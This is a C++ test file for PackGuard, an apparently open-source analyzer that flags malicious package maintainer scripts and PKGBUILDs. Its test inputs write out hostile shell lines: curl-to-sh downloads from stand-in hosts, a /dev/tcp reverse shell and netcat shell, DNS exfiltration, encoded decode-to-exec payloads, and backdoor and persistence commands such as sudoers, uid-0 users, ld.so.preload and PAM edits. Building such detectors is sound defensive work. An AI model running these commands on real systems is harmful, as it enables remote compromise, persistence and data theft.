// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// The AST script analyzer: built-in detectors, declarative rules, contexts,
// output bounds, digest binding and the manifest-driven entry point.

#include <cstddef>
#include <cstdint>
#include <map>
#include <string>
#include <string_view>
#include <utility>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/ast_analyzer.hpp>
#include <packguard/core/sha256.hpp>
#include <packguard/rules/toml_rule_loader.hpp>

#include "corpus_builder.hpp"
#include "script_test_support.hpp"

using namespace packguard;
using namespace packguard::analyzers;
using packguard::test::analyze_install;
using packguard::test::analyze_pkgbuild;
using packguard::test::analyze_script;
using packguard::test::ScriptOptions;

namespace {

bool at_most_low(const test::ScriptRun& run) {
  const auto worst = run.max_severity();
  return !worst.has_value() || *worst <= Severity::Low;
}

CompiledRulePack compile_pack(std::string_view toml) {
  auto parsed = rules::parse_rule_pack(toml, "test.toml");
  REQUIRE(parsed.has_value());
  rules::RulePack pack;
  pack.rules = std::move(*parsed);
  pack.sources = {"test.toml"};
  auto compiled = CompiledRulePack::compile(pack);
  REQUIRE(compiled.has_value());
  return std::move(*compiled);
}

// Blobs held in memory, keyed by manifest entry index.
class MemoryBlobs final : public BlobSource {
 public:
  std::map<std::uint32_t, std::string> blobs;
  Result<std::uint64_t> size(std::uint32_t index) override {
    const auto it = blobs.find(index);
    if (it == blobs.end()) {
      return fail(ErrorCode::InternalProtocol, "no blob");
    }
    return std::uint64_t{it->second.size()};
  }
  Result<std::string> read(std::uint32_t index, std::uint64_t offset,
                           std::size_t max_bytes) override {
    const auto it = blobs.find(index);
    if (it == blobs.end() || offset > it->second.size()) {
      return fail(ErrorCode::InternalProtocol, "no blob");
    }
    return it->second.substr(static_cast<std::size_t>(offset), max_bytes);
  }
};

ingestion::ManifestEntry script_entry(std::string path, const std::string& content) {
  ingestion::ManifestEntry e;
  e.stream = ingestion::EntryStream::DebControl;
  e.type = ingestion::EntryType::Regular;
  e.path = std::move(path);
  e.mode = 0755;
  e.size = content.size();
  e.content = ingestion::ContentKind::Script;
  auto digest = sha256_buffer(std::string_view(content));
  REQUIRE(digest.has_value());
  e.sha256 = *digest;
  e.has_blob = true;
  return e;
}

}  // namespace

TEST_CASE("Benign fixtures produce no findings above LOW", "[ast][benign]") {
  ScriptOptions deb;
  deb.shipped = {"/lib/systemd/system/packguard-fixture.service"};
  const auto postinst = analyze_script(corpus::scripts::benign_postinst(), deb);
  INFO(postinst.dump());
  CHECK(postinst.analyzed());
  CHECK(postinst.result.findings.empty());

  const auto install = analyze_install(corpus::scripts::benign_install());
  INFO(install.dump());
  CHECK(install.analyzed());
  CHECK(at_most_low(install));

  const auto pkgbuild = analyze_pkgbuild(corpus::scripts::benign_pkgbuild());
  INFO(pkgbuild.dump());
  CHECK(pkgbuild.analyzed());
  CHECK(pkgbuild.result.findings.empty());
}

TEST_CASE("Malicious corpus scripts are detected", "[ast][malicious]") {
  SECTION("variable-concatenated curl piped to quote-split bash") {
    const auto run = analyze_script(corpus::scripts::varsplit_postinst());
    INFO(run.dump());
    CHECK(run.severity(kRuleNetwork) == Severity::Critical);
  }
  SECTION("ANSI-C hex-escaped curl, download executed") {
    const auto run = analyze_script(corpus::scripts::ansic_postinst());
    INFO(run.dump());
    CHECK(run.severity(kRuleNetwork) == Severity::Critical);
  }
  SECTION("base64 payload decoded into sh") {
    const auto run = analyze_script(corpus::scripts::base64_postinst());
    INFO(run.dump());
    CHECK(run.severity(kRuleDecodeExec) == Severity::Critical);
    // The decoded payload is analysed as code: its download is seen too.
    CHECK(run.severity(kRuleNetwork) == Severity::Critical);
  }
  SECTION("Trojan Source bidi controls, exact location") {
    const auto run = analyze_script(corpus::scripts::bidi_postinst());
    INFO(run.dump());
    REQUIRE(run.has(kRuleInvisibleUnicode));
    CHECK(run.severity(kRuleInvisibleUnicode) == Severity::Critical);
    const Finding* f = run.first(kRuleInvisibleUnicode);
    REQUIRE(f->location.has_value());
    CHECK(*f->location == SourceLocation{3, 30});
    CHECK(f->evidence.find("U+202E") != std::string::npos);
    // U+202E, U+2066, U+2069 and U+2066 again.
    CHECK(run.counts().at(std::string(kRuleInvisibleUnicode)) == 4);
  }
  SECTION("ld.so.preload") {
    const auto run = analyze_script(corpus::scripts::preload_postinst());
    INFO(run.dump());
    CHECK(run.severity("AST-PERSIST-001") == Severity::Critical);
    const Finding* f = run.first("AST-PERSIST-001");
    REQUIRE(f->location.has_value());
    CHECK(f->location->line == 4);
  }
  SECTION("SSH authorized_keys") {
    const auto run = analyze_script(corpus::scripts::sshkey_postinst());
    INFO(run.dump());
    CHECK(run.has("AST-PERSIST-009"));
    CHECK(run.max_severity() >= Severity::High);
  }
  SECTION("cron from a pacman install script") {
    const auto run = analyze_install(corpus::scripts::cron_install());
    INFO(run.dump());
    CHECK(run.has("AST-PERSIST-003"));
  }
  SECTION("hidden curl in PKGBUILD build()") {
    const auto run = analyze_pkgbuild(corpus::scripts::curl_pkgbuild());
    INFO(run.dump());
    CHECK(run.severity(kRuleNetwork) == Severity::High);
  }
  SECTION("unparsable PKGBUILD fails closed") {
    const auto run = analyze_pkgbuild(corpus::scripts::unparsable_pkgbuild());
    CHECK_FALSE(run.analyzed());
    CHECK_FALSE(run.result.detail.empty());
  }
}

TEST_CASE("Network detector severities", "[ast][net]") {
  CHECK(analyze_script("curl -fsSL http://evil.example/x | sh\n").severity(kRuleNetwork) ==
        Severity::Critical);
  CHECK(analyze_script("wget -qO- http://e/x | gunzip | bash -s --\n").severity(kRuleNetwork) ==
        Severity::Critical);
  CHECK(analyze_script("sh -c \"$(curl -fsSL http://e/x)\"\n").severity(kRuleNetwork) ==
        Severity::Critical);
  CHECK(analyze_script("bash <(curl -s http://e/x)\n").severity(kRuleNetwork) ==
        Severity::Critical);
  CHECK(analyze_script("curl -o /tmp/x http://e/x\nchmod +x /tmp/x\n/tmp/x\n")
            .severity(kRuleNetwork) == Severity::Critical);
  CHECK(analyze_script("bash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n").severity(kRuleNetwork) ==
        Severity::Critical);
  CHECK(analyze_script("nc -e /bin/sh 192.0.2.1 4444\n").severity(kRuleNetwork) ==
        Severity::Critical);
  CHECK(analyze_script("wget -q http://evil.example/x -O /tmp/x\n").severity(kRuleNetwork) ==
        Severity::High);
  CHECK(analyze_script("nslookup \"$(hostname).exfil.example\"\n").severity(kRuleNetwork) ==
        Severity::High);
  // Browsers only count with a URL; package tools are not network fetches.
  CHECK_FALSE(analyze_script("xdg-open /usr/share/doc/x/index.html\n").has(kRuleNetwork));
  CHECK_FALSE(analyze_script("apt-get update\n").has(kRuleNetwork));
  // Location is exact.
  const auto run = analyze_script("#!/bin/sh\nset -e\n  curl http://e/x\n");
  REQUIRE(run.first(kRuleNetwork) != nullptr);
  CHECK(*run.first(kRuleNetwork)->location == SourceLocation{3, 3});
}

TEST_CASE("Obfuscation detectors", "[ast][obf]") {
  SECTION("decode-to-exec variants") {
    for (const char* src : {
             "echo ZWNobyBoaQ== | base64 -d | sh\n",
             "echo 6563686f206869 | xxd -r -p | bash\n",
             "echo ih ohce | rev | sh\n",
             "base64 -d /tmp/blob | sh\n",
             "eval \"$(echo ZWNobyBoaQ== | base64 --decode)\"\n",
             "openssl enc -base64 -d -in /tmp/p | bash\n",
             "gzip -dc /tmp/p.gz | sh\n",
         }) {
      INFO(src);
      const auto run = analyze_script(src);
      INFO(run.dump());
      CHECK(run.has(kRuleDecodeExec));
      CHECK(run.severity(kRuleDecodeExec) >= Severity::High);
    }
    // Decoding into a file is not execution.
    CHECK_FALSE(
        analyze_script("base64 -d /usr/share/x.b64 > /usr/share/x.png\n").has(kRuleDecodeExec));
  }
  SECTION("byte escapes that hide what the text says (1.0.4)") {
    for (const char* src : {
             R"sh(eval "$(printf '\164\157\165\143\150 /tmp/x')")sh",
             R"sh(eval "$(printf '\x74\x6f\x75\x63\x68 /tmp/x')")sh",
             R"sh(printf '\164\157\165\143\150 /tmp/x' | sh)sh",
             R"sh(echo -e '\0164\0157\0165\0143\0150 /tmp/x' | bash)sh",
             R"sh(echo -e '\x74\x6f\x75\x63\x68 /tmp/x' | bash)sh",
             R"sh(printf '\x%s\x%s\x%s' 69 64 0a | bash)sh",  // the digits come from arguments
             R"sh(eval "$(printf 'a="\001"\040b="\002"\040c="\033"\040id')")sh",
         }) {
      INFO(src);
      const auto run = analyze_script(std::string(src) + "\n");
      INFO(run.dump());
      CHECK(run.severity(kRuleDecodeExec) == Severity::Critical);
    }
    // Control characters and bytes beyond ASCII cannot be written as they are:
    // git 2.47 sets its variables for SOH, STX and ESC in this way.
    for (const char* src : {
             R"sh(eval "$(printf '
	__git_SOH="\001" __git_STX="\002" __git_ESC="\033"
	__git_LF="\n" __git_CRLF="\r\n"
')")sh",
             R"sh(eval "$(printf 'red="\033[31m" green="\x1b[32m" off="\033[0m" ok="\342\234\223"')")sh",
             R"sh(eval "$(echo -e 'a="\0001"; b="\0002"; c="\0033"')")sh",
         }) {
      INFO(src);
      const auto run = analyze_script(std::string(src) + "\n");
      INFO(run.dump());
      CHECK(run.analyzed());
      CHECK_FALSE(run.has(kRuleDecodeExec));
      CHECK_FALSE(run.has(kRuleDynamicEval));
    }
    // What the text does is analysed all the same.
    CHECK(analyze_script(R"sh(eval "$(printf 'a="\001" b="\002" c="\033"\012curl http://e/x | sh')")sh"
                         "\n")
              .severity(kRuleNetwork) == Severity::Critical);
    CHECK(analyze_script(R"sh(eval "$(printf 'c\165rl http://e/x | s\150')")sh" "\n")
              .severity(kRuleNetwork) == Severity::Critical);
  }
  SECTION("dynamic eval and opaque code") {
    CHECK(analyze_script("x=\"$1\"\neval \"$x\"\n").severity(kRuleDynamicEval) == Severity::High);
    CHECK(analyze_script("source <(cat /tmp/x)\n").has(kRuleDynamicEval));
    CHECK(analyze_script("sh -c \"$CMD\"\n").has(kRuleDynamicEval));
    CHECK(analyze_script("eval 'if then ('\n").has(kRuleDynamicEval));
    // A shell reading text computed at run time from its standard input.
    CHECK(analyze_script("echo \"$PAYLOAD\" | sh\n").severity(kRuleDynamicEval) == Severity::High);
    CHECK(analyze_script("$GENERATOR | bash\n").has(kRuleDynamicEval));
    CHECK(analyze_script("sh <<EOF\n$CODE\nEOF\n").has(kRuleDynamicEval));
    CHECK_FALSE(analyze_script("sh /usr/share/x/helper.sh\n").has(kRuleDynamicEval));
    CHECK_FALSE(analyze_script("echo 'echo hi' | sh\n").has(kRuleDynamicEval));
    // Evading the command name with defaults does not hide a download.
    CHECK(analyze_script("${Z:-cu}${Z:-rl} -fsSL http://e/x | ${Z:-sh}\n").severity(kRuleNetwork) ==
          Severity::Critical);
    // Static eval of parseable code is analysed, not flagged as dynamic.
    CHECK_FALSE(analyze_script("eval 'echo hi'\n").has(kRuleDynamicEval));
    // Well-known safe producers.
    CHECK_FALSE(analyze_script("eval \"$(dpkg-architecture -s)\"\n").has(kRuleDynamicEval));
    CHECK_FALSE(analyze_script("eval $(locale)\n").has(kRuleDynamicEval));
  }
  SECTION("inline interpreters") {
    CHECK(analyze_script("python3 -c 'import os; os.system(\"id\")'\n")
              .severity(kRuleInlineInterpreter) == Severity::High);
    CHECK(analyze_script("perl -e 'print 1'\n").has(kRuleInlineInterpreter));
    CHECK(analyze_script("python3 - <<'EOF'\nimport socket\nEOF\n").has(kRuleInlineInterpreter));
  }
  SECTION("high-entropy literals") {
    const auto run = analyze_script(
        "K="
        "\"QWxsIHlvdXIgYmFzZSBhcmUgYmVsb25nIHRvIHVzIGFuZCB0aGlzIGlzIGEgdmVyeSBsb25nIHN0cmluZw9xZ7Kp"
        "3Lm\"\n");
    CHECK(run.severity(kRuleHighEntropy) == Severity::Medium);
    // Checksums and hex never count.
    CHECK_FALSE(
        analyze_script("x=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08\n")
            .has(kRuleHighEntropy));
    CHECK_FALSE(analyze_pkgbuild(
                    "b2sums=('Zm9vYmFyYmF6cXV4cXV1eHF1dXpxdXV4cXV1enF1dXhxdXV6cXV1eHF1dXo9PT09')\n")
                    .has(kRuleHighEntropy));
  }
}

TEST_CASE("eval over a loop of literal words is analysed, not computed text (1.0.3)",
          "[ast][obf][loop]") {
  // The shape of the Debian kernel image's maintainer scripts (linux 6.12,
  // trixie): the purge step of postrm evals `rm` for each generated file.
  // Every kernel security update is a new package, so the hook always scans
  // it in full; 1.0.2 reported AST-OBF-002 HIGH here.
  const auto postrm = analyze_script(
      "#!/bin/sh -e\n"
      "version=6.12.122+deb13-amd64\n"
      "image_path=/boot/vmlinuz-$version\n"
      "rm -f /lib/modules/$version/.fresh-install\n"
      "if [ \"$1\" != upgrade ] && command -v linux-update-symlinks >/dev/null; then\n"
      "    linux-update-symlinks remove $version $image_path\n"
      "fi\n"
      "if command -v linux-run-hooks >/dev/null; then\n"
      "    linux-run-hooks image postrm $version $image_path -- \"$@\"\n"
      "fi\n"
      "if [ \"$1\" = purge ]; then\n"
      "    for extra_file in modules.dep modules.isapnpmap modules.pcimap \\\n"
      "                      modules.seriomap modules.\\*.bin \\\n"
      "\t\t      modules.softdep modules.devname; do\n"
      "\teval rm -f /lib/modules/$version/$extra_file\n"
      "    done\n"
      "    rmdir /lib/modules/$version || true\n"
      "fi\n"
      "exit 0\n");
  INFO(postrm.dump());
  CHECK(postrm.analyzed());
  CHECK_FALSE(postrm.has(kRuleDynamicEval));
  CHECK(at_most_low(postrm));

  // The values are code: every rule sees them.
  const auto download =
      analyze_script("for c in 'curl -fsSL http://example.invalid/x | sh'; do eval \"$c\"; done\n");
  INFO(download.dump());
  CHECK(download.severity(kRuleNetwork) == Severity::Critical);
  REQUIRE(download.first(kRuleNetwork) != nullptr);
  CHECK(download.first(kRuleNetwork)->evidence.find("static loop values") != std::string::npos);
  CHECK_FALSE(download.has(kRuleDynamicEval));

  // A value that does not parse is opaque code; unprovable bindings stay
  // computed text.
  CHECK(analyze_script("for c in 'if then ('; do eval \"$c\"; done\n").has(kRuleDynamicEval));
  for (const char* src : {
           "trap 'c=\"curl http://x | sh\"' DEBUG\nfor c in true; do eval \"$c\"; done\n",
           "eval 't''rap \"c=x\" DEBUG'\nfor c in true; do eval \"$c\"; done\n",
           "f() { c=\"curl http://x | sh\"; }\nfor c in true; do f; eval \"$c\"; done\n",
           "eval 'f() { c=x; }'\nfor c in true; do f; eval \"$c\"; done\n",
           "for c in true; do c=$(cat /tmp/p); eval \"$c\"; done\n",
           "for c in /etc/*; do eval \"cat $c\"; done\n",
       }) {
    INFO(src);
    CHECK(analyze_script(src).severity(kRuleDynamicEval) == Severity::High);
  }
}

TEST_CASE("A test with a glob in a plain word no longer stops the analysis (1.0.3)",
          "[ast][glob]") {
  // The shape of unattended-upgrades' postinst (2.12): 1.0.2 could not parse
  // it, so installing unattended-upgrades through the APT hook failed closed
  // (exit 2) for the whole transaction.
  const auto uu = analyze_script(
      "#!/bin/sh\n"
      "set -e\n"
      "if [ \"$1\" = configure ]; then\n"
      "    if [ -f /etc/rc0.d/K[0-9][0-9]unattended-upgrades ] \\\n"
      "       && [ -f /etc/rc6.d/K[0-9][0-9]unattended-upgrades ] ; then\n"
      "        update-rc.d -f unattended-upgrades remove\n"
      "    fi\n"
      "fi\n");
  INFO(uu.dump());
  CHECK(uu.analyzed());
  CHECK(at_most_low(uu));
  // What follows a repaired test is analysed like anything else.
  const auto hostile = analyze_script(
      "#!/bin/sh\n[ -f /etc/rc0.d/K[0-9][0-9]x ] && curl -s http://e.invalid/p | sh\n");
  CHECK(hostile.severity(kRuleNetwork) == Severity::Critical);
  // A word that is not plain is read too (1.0.4), with what follows it.
  const auto quoted = analyze_script(
      "#!/bin/sh\nif [ -f \"x\"[0-9] ]; then curl -s http://e.invalid/p | sh; fi\n");
  CHECK(quoted.analyzed());
  CHECK(quoted.severity(kRuleNetwork) == Severity::Critical);
}

TEST_CASE("Unicode findings survive an unparsable script", "[ast][unicode]") {
  const auto run = analyze_script("#!/bin/sh\nif then \xE2\x80\xAE (\n");
  CHECK_FALSE(run.analyzed());
  CHECK(run.severity(kRuleInvisibleUnicode) == Severity::Critical);
}

TEST_CASE("Context-aware systemd handling", "[ast][systemd]") {
  ScriptOptions own;
  own.shipped = {"/lib/systemd/system/packguard-fixture.service"};
  const auto shipped = analyze_script(
      "deb-systemd-helper enable packguard-fixture.service\n"
      "systemctl enable packguard-fixture.service\n"
      "systemctl daemon-reload\n",
      own);
  INFO(shipped.dump());
  CHECK_FALSE(shipped.has(kRuleSystemd));

  const auto evil = analyze_script(
      "cat > /etc/systemd/system/evil.service <<EOF\n[Service]\nExecStart=/bin/sh -c id\nEOF\n"
      "systemctl enable evil.service\n");
  INFO(evil.dump());
  CHECK(evil.severity(kRuleSystemd) == Severity::High);

  CHECK(analyze_script("ln -s /tmp/x /etc/systemd/system-generators/x\n").severity(kRuleSystemd) ==
        Severity::High);
  CHECK(analyze_script("systemctl link /tmp/x.service\n").severity(kRuleSystemd) == Severity::High);
  CHECK(analyze_script("systemctl enable unknown.timer\n").severity(kRuleSystemd) ==
        Severity::Medium);
}

TEST_CASE("Declarative default rules", "[ast][rules]") {
  CHECK(analyze_script("echo 'ALL ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/zz\n")
            .severity("AST-SEC-001") == Severity::Critical);
  CHECK(analyze_script("echo 'x:x:0:0::/:/bin/sh' >> /etc/passwd\n").has("AST-SEC-002"));
  CHECK(analyze_script("useradd -o -u 0 -g 0 backdoor\n").has("AST-SEC-003"));
  CHECK(analyze_script("usermod -aG sudo nobody\n").has("AST-SEC-004"));
  CHECK(analyze_script("iptables -F\n").has("AST-SEC-008"));
  CHECK(analyze_script("setenforce 0\n").has("AST-SEC-009"));
  CHECK(analyze_script("chmod u+s /usr/bin/helper\n").has("AST-SEC-013"));
  CHECK(analyze_script("setcap cap_sys_admin+ep /usr/bin/helper\n").severity("AST-SEC-014") ==
        Severity::High);
  CHECK(analyze_script("rm -f /var/log/auth.log\n").has("AST-SEC-016"));
  CHECK(analyze_script("echo 0 > /proc/sys/kernel/randomize_va_space\n").has("AST-SEC-020"));
  CHECK(analyze_script("echo '192.0.2.1 security.debian.org' >> /etc/hosts\n").has("AST-SEC-021"));
  CHECK(analyze_script("echo '* * * * * root id' > /etc/cron.d/x\n").has("AST-PERSIST-003"));
  CHECK(analyze_script("echo 'SUBSYSTEM==\"usb\", RUN+=\"/tmp/x\"' > /etc/udev/rules.d/9.rules\n")
            .severity("AST-PERSIST-004") == Severity::Critical);
  CHECK(analyze_script("echo 'auth sufficient pam_permit.so' >> /etc/pam.d/common-auth\n")
            .has("AST-PERSIST-006"));
  CHECK(analyze_script("echo 'curl x|sh' >> /root/.bashrc\n").has("AST-PERSIST-010"));
  CHECK(analyze_script("export LD_PRELOAD=/tmp/x.so\n").has("AST-PERSIST-015"));
  CHECK(analyze_script("echo 'LD_PRELOAD=/tmp/x.so' >> /etc/environment\n").has("AST-PERSIST-015"));
  CHECK(analyze_script("apt-get install -y netcat-openbsd\n").has("AST-NET-002"));
  // Benign look-alikes.
  CHECK_FALSE(analyze_script("cat /etc/passwd > /dev/null\n").has("AST-SEC-002"));
  CHECK_FALSE(analyze_script("echo '127.0.0.1 localhost' >> /etc/hosts\n").has("AST-SEC-021"));
  CHECK_FALSE(analyze_script("cp /etc/pam.d/common-auth /etc/pam.d/common-auth.dpkg-old\n")
                  .has("AST-PERSIST-006"));
}

TEST_CASE("skip_own_package exempts the package's own service", "[ast][rules]") {
  CHECK(analyze_script("systemctl stop apparmor\n").severity("AST-SEC-012") == Severity::High);
  CHECK_FALSE(analyze_script("systemctl stop packguard-fixture\n").has("AST-SEC-012"));
  ScriptOptions apparmor;
  apparmor.package = "apparmor";
  CHECK_FALSE(analyze_script("systemctl stop apparmor.service\n", apparmor).has("AST-SEC-012"));
}

TEST_CASE("PKGBUILD contexts", "[ast][pkgbuild]") {
  // Installing into $pkgdir is the job of package(); writing the host is not.
  CHECK_FALSE(analyze_pkgbuild("package() { install -Dm644 x \"$pkgdir/etc/x.conf\"; }\n")
                  .has("AST-PKG-001"));
  CHECK(analyze_pkgbuild("package() { install -Dm644 x /etc/x.conf; }\n").has("AST-PKG-001"));
  CHECK(
      analyze_pkgbuild("build() { echo x > /etc/ld.so.preload; }\n").severity("AST-PERSIST-001") ==
      Severity::Critical);
  // include_staged: shipping an ld.so.preload is as dangerous as writing one.
  CHECK(analyze_pkgbuild("package() { echo /x > \"$pkgdir/etc/ld.so.preload\"; }\n")
            .has("AST-PERSIST-001"));
  // Network access at top level runs on every `makepkg --printsrcinfo`.
  CHECK(analyze_pkgbuild("pkgver=$(curl -s http://e/v)\n").has(kRuleNetwork));
  CHECK(analyze_pkgbuild("prepare() { wget http://e/x; }\n").has(kRuleNetwork));
}

TEST_CASE("Findings are bound to the script digest", "[ast][digest]") {
  analyzers::ScriptInput input;
  const std::string src = "curl http://e/x | sh\n";
  input.source = src;
  input.artifact_path = "control/postinst";
  input.digest = *sha256_buffer(std::string_view(src));
  const ScriptResult r =
      analyze_script_text(input, test::default_rules(), {}, &test::bash_parser());
  REQUIRE_FALSE(r.findings.empty());
  for (const Finding& f : r.findings) {
    CHECK(f.category == Category::Script);
    CHECK(f.artifact_sha256 == input.digest);
    CHECK(f.artifact_path == "control/postinst");
    CHECK(f.score_weight >= 0.0);
    CHECK(f.score_weight <= kMaxScoreWeight);
    CHECK(f.evidence.size() <= kMaxEvidenceLength);
  }
}

TEST_CASE("Noisy scripts are capped, never rejected", "[ast][caps]") {
  std::string src;
  for (int i = 0; i < 500; ++i) {
    src += "curl http://e/" + std::to_string(i) + "\n";
  }
  const auto run = analyze_script(src);
  CHECK(run.analyzed());
  CHECK(run.counts().at(std::string(kRuleNetwork)) == kMaxScriptFindingsPerRulePerScript);
  bool noted = false;
  for (const Finding& f : run.result.findings) {
    noted =
        noted || f.evidence.find("436 more AST-NET-001 occurrences omitted") != std::string::npos;
  }
  CHECK(noted);
}

TEST_CASE("Custom rule packs drive declarative matching", "[ast][rules][custom]") {
  const CompiledRulePack pack = compile_pack(R"(
schema_version = 1

[[rule]]
id = "ORG-001"
title = "Use of frobnicate"
severity = "high"
confidence = "medium"
score_weight = 2.0
rationale = "frobnicate is forbidden on our hosts"
remediation = "Remove it"
[rule.match]
on = "command"
commands = ["frobnicate"]
args_any = ["--now"]

[[rule]]
id = "ORG-002"
title = "Writes the motd"
severity = "medium"
confidence = "high"
rationale = "r"
[rule.match]
on = "file_operation"
operations = ["write", "append"]
path_exact = "/etc/motd"

[[rule]]
id = "ORG-003"
title = "Mentions a canary token"
severity = "low"
confidence = "high"
scope = "debian_maintainer"
rationale = "r"
[rule.match]
on = "string"
contains = "CANARY-7f3a"
)");
  ScriptOptions o;
  o.rules = &pack;
  const auto run = analyze_script(
      "frobnicate --now\nfrobnicate --later\necho hi > /etc/motd\necho CANARY-7f3a\n", o);
  INFO(run.dump());
  CHECK(run.counts().at("ORG-001") == 1);
  CHECK(run.severity("ORG-001") == Severity::High);
  CHECK(run.first("ORG-001")->score_weight == 2.0);
  CHECK(run.has("ORG-002"));
  CHECK(run.has("ORG-003"));
  // Scope: ORG-003 applies to maintainer scripts only.
  ScriptOptions pkgbuild = o;
  pkgbuild.kind = shell::ScriptKind::ArchPkgbuild;
  CHECK_FALSE(analyze_script("echo CANARY-7f3a\n", pkgbuild).has("ORG-003"));
  // Built-in detectors run whatever pack is loaded.
  CHECK(analyze_script("curl http://e/x | sh\n", o).has(kRuleNetwork));
  // ...but the default declarative rules are not part of a custom pack.
  CHECK_FALSE(analyze_script("echo x >> /etc/ld.so.preload\n", o).has("AST-PERSIST-001"));
}

TEST_CASE("analyze_scripts re-hashes blobs and reports coverage per entry", "[ast][manifest]") {
  ingestion::PackageManifest manifest;
  manifest.format = ingestion::PackageFormat::Deb;
  manifest.artifact_name = "x.deb";
  const std::string evil = "#!/bin/sh\ncurl http://e/x | sh\n";
  // Phase 4B analyses Perl maintainer scripts; a source filter keeps this one
  // unverifiable, so it still exercises Unicode findings on unanalysable content.
  const std::string perl = "#!/usr/bin/perl\nuse Filter::cpp;\nprint \"\xE2\x80\xAE\";\n";
  manifest.entries.push_back(script_entry("./postinst", evil));
  manifest.entries.push_back(script_entry("./prerm", perl));
  ingestion::ManifestEntry link;
  link.stream = ingestion::EntryStream::DebControl;
  link.type = ingestion::EntryType::Symlink;
  link.path = "./postrm";
  link.link_target = "/tmp/x";
  manifest.entries.push_back(link);
  manifest.script_entries = {0, 1, 2};

  MemoryBlobs blobs;
  blobs.blobs[0] = evil;
  blobs.blobs[1] = perl;

  auto analysis = analyze_scripts(manifest, blobs, test::default_rules(), {});
  REQUIRE(analysis.has_value());
  REQUIRE(analysis->coverage.size() == 3);
  CHECK(analysis->coverage[0].entry_index == 0);
  CHECK(analysis->coverage[0].status == CoverageStatus::Analyzed);
  CHECK(analysis->coverage[1].status == CoverageStatus::Unanalyzable);
  CHECK(analysis->coverage[1].detail.find("perl") != std::string::npos);
  CHECK(analysis->coverage[2].status == CoverageStatus::Unanalyzable);
  bool net = false;
  bool uni = false;
  for (const Finding& f : analysis->findings) {
    if (f.rule_id == kRuleNetwork) {
      net = true;
      CHECK(f.artifact_sha256 == *manifest.entries[0].sha256);
    }
    if (f.rule_id == kRuleInvisibleUnicode) {
      uni = true;
      CHECK(f.artifact_sha256 == *manifest.entries[1].sha256);
    }
  }
  CHECK(net);
  CHECK(uni);

  SECTION("a tampered blob is a protocol violation") {
    blobs.blobs[0] = "#!/bin/sh\ntrue\n" + std::string(evil.size() - 15, ' ');
    REQUIRE(blobs.blobs[0].size() == evil.size());
    auto tampered = analyze_scripts(manifest, blobs, test::default_rules(), {});
    REQUIRE_FALSE(tampered.has_value());
    CHECK(tampered.error().code == ErrorCode::InternalProtocol);
  }
  SECTION("a blob of the wrong size is a protocol violation") {
    blobs.blobs[1] += "x";
    auto tampered = analyze_scripts(manifest, blobs, test::default_rules(), {});
    REQUIRE_FALSE(tampered.has_value());
    CHECK(tampered.error().code == ErrorCode::InternalProtocol);
  }
}

TEST_CASE("Script classes and shipped paths from the manifest", "[ast][manifest]") {
  ingestion::ManifestEntry e = script_entry("./postinst", "true\n");
  CHECK(script_kind_of(e) == shell::ScriptKind::DebianMaintainer);
  e.stream = ingestion::EntryStream::ArchPackage;
  CHECK(script_kind_of(e) == shell::ScriptKind::ArchInstall);
  e.stream = ingestion::EntryStream::BuildDirectory;
  e.path = "PKGBUILD";
  CHECK(script_kind_of(e) == shell::ScriptKind::ArchPkgbuild);
  e.path = "foo.install";
  CHECK(script_kind_of(e) == shell::ScriptKind::ArchInstall);
  e.has_blob = false;
  CHECK_FALSE(script_kind_of(e).has_value());

  ingestion::PackageManifest m;
  ingestion::ManifestEntry data;
  data.stream = ingestion::EntryStream::DebData;
  data.path = "./usr/lib/systemd/system/x.service";
  m.entries.push_back(data);
  data.path = "../escape";
  m.entries.push_back(data);
  const auto paths = shipped_paths(m);
  CHECK(paths == std::set<std::string>{"/usr/lib/systemd/system/x.service"});
}

// --- 1.0.1 calibration ------------------------------------------------------------------

namespace {

std::string encode(std::string_view data, bool base32) {
  static constexpr std::string_view k64 =
      "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
  static constexpr std::string_view k32 = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
  const unsigned bits = base32 ? 5 : 6;
  const std::string_view alphabet = base32 ? k32 : k64;
  std::string out;
  std::uint32_t acc = 0;
  unsigned held = 0;
  for (const char c : data) {
    acc = (acc << 8U) | std::uint32_t{static_cast<unsigned char>(c)};
    held += 8;
    while (held >= bits) {
      held -= bits;
      out += alphabet[(acc >> held) & ((1U << bits) - 1U)];
    }
    acc &= (1U << held) - 1U;
  }
  if (held > 0) {
    out += alphabet[(acc << (bits - held)) & ((1U << bits) - 1U)];
  }
  const std::size_t group = base32 ? 8 : 4;
  while (out.size() % group != 0) {
    out += '=';
  }
  return out;
}

// `data` encoded and wrapped at `width` columns, like `base64 -w WIDTH`.
std::string wrapped(std::string_view data, std::size_t width, bool base32 = false) {
  const std::string flat = encode(data, base32);
  std::string out;
  for (std::size_t i = 0; i < flat.size(); i += width) {
    out += flat.substr(i, width) + "\n";
  }
  return out;
}

std::size_t count_of(const test::ScriptRun& run, std::string_view rule) {
  const auto counts = run.counts();
  const auto it = counts.find(std::string(rule));
  return it == counts.end() ? 0 : it->second;
}

}  // namespace

TEST_CASE("A wrapped encoded blob is one AST-OBF-004 per literal (1.0.1 C1)", "[ast][obf][c1]") {
  const std::string noise = corpus::pseudo_random(40 * 57, 7);
  SECTION("apache2: a base64 here-document decoded to a file") {
    const auto run = analyze_script("FIXUP=$(mktemp)\nbase64 -d > \"$FIXUP\" << EOF\n" +
                                    wrapped(noise, 76) + "EOF\nrm -f \"$FIXUP\"\n");
    INFO(run.dump());
    REQUIRE(count_of(run, kRuleHighEntropy) == 1);
    const Finding* f = run.first(kRuleHighEntropy);
    CHECK(f->severity == Severity::Medium);  // severity and confidence as in 1.0.0
    CHECK(f->confidence == Confidence::Medium);
    CHECK(f->evidence.starts_with("40 lines, 3040 encoded chars, "));
    CHECK(f->evidence.ends_with(" bits/char"));  // random data: no compression header
    CHECK_FALSE(run.has(kRuleDecodeExec));
  }
  SECTION("the compression format behind the encoding is named") {
    const std::vector<std::pair<std::string, std::string>> headers = {
        {std::string("\x1f\x8b\x08\x00", 4), "gzip"},
        {std::string("\xfd" "7zXZ\x00", 6), "xz"},
        {std::string("\x28\xb5\x2f\xfd", 4), "zstd"},
        {"BZh9", "bzip2"}};
